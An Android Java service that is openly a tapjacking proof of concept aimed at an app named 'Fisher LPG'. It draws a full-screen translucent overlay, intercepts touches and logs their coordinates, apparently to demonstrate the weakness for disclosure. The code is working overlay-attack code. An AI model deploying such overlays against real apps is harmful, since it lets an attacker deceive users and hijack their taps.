package com.pavan.tapchecking;

import android.app.Service;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.PixelFormat;
import android.os.Build;
import android.os.IBinder;
import android.util.Log;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.TextView;

public class OverlayService extends Service {

    private static final String TAG = "TapChecking_POC";
    private WindowManager windowManager;
    private View overlayView;

    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        showOverlay();
        return START_STICKY;
    }

    private void showOverlay() {
        windowManager = (WindowManager) getSystemService(WINDOW_SERVICE);

        // Create overlay view
        overlayView = new View(this);

        // Semi-transparent red overlay — visible for demo
        overlayView.setBackgroundColor(Color.argb(120, 255, 0, 0));

        // Add text label
        TextView label = new TextView(this);
        label.setText("TAPJACKING POC\nby Pavan\nVULNERABLE!");
        label.setTextColor(Color.WHITE);
        label.setTextSize(18);
        label.setGravity(Gravity.CENTER);
        label.setBackgroundColor(Color.argb(200, 200, 0, 0));

        // WindowManager params
        int layoutFlag;
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            layoutFlag = WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY;
        } else {
            layoutFlag = WindowManager.LayoutParams.TYPE_PHONE;
        }

        WindowManager.LayoutParams params = new WindowManager.LayoutParams(
                WindowManager.LayoutParams.MATCH_PARENT,
                WindowManager.LayoutParams.MATCH_PARENT,
                layoutFlag,
                WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE |
                WindowManager.LayoutParams.FLAG_LAYOUT_IN_SCREEN,
                PixelFormat.TRANSLUCENT
        );

        params.gravity = Gravity.TOP | Gravity.START;

        // Touch listener — intercept touches
        overlayView.setOnTouchListener(new View.OnTouchListener() {
            @Override
            public boolean onTouch(View v, MotionEvent event) {
                if (event.getAction() == MotionEvent.ACTION_DOWN) {
                    float x = event.getRawX();
                    float y = event.getRawY();
                    Log.d(TAG, "TAPJACKING: Touch intercepted at X=" + x + " Y=" + y);
                    Log.d(TAG, "TAPJACKING: Fisher LPG user tapped here — HIJACKED!");
                }
                // Return false = pass touch to app below (for demo)
                // Return true = block touch completely
                return false;
            }
        });

        try {
            windowManager.addView(overlayView, params);
            windowManager.addView(label, new WindowManager.LayoutParams(
                    WindowManager.LayoutParams.WRAP_CONTENT,
                    WindowManager.LayoutParams.WRAP_CONTENT,
                    layoutFlag,
                    WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE,
                    PixelFormat.TRANSLUCENT
            ));
            Log.d(TAG, "TAPJACKING: Overlay started on Fisher LPG!");
        } catch (Exception e) {
            Log.e(TAG, "Error: " + e.getMessage());
        }
    }

    @Override
    public void onDestroy() {
        super.onDestroy();
        if (overlayView != null && windowManager != null) {
            windowManager.removeView(overlayView);
        }
    }
}
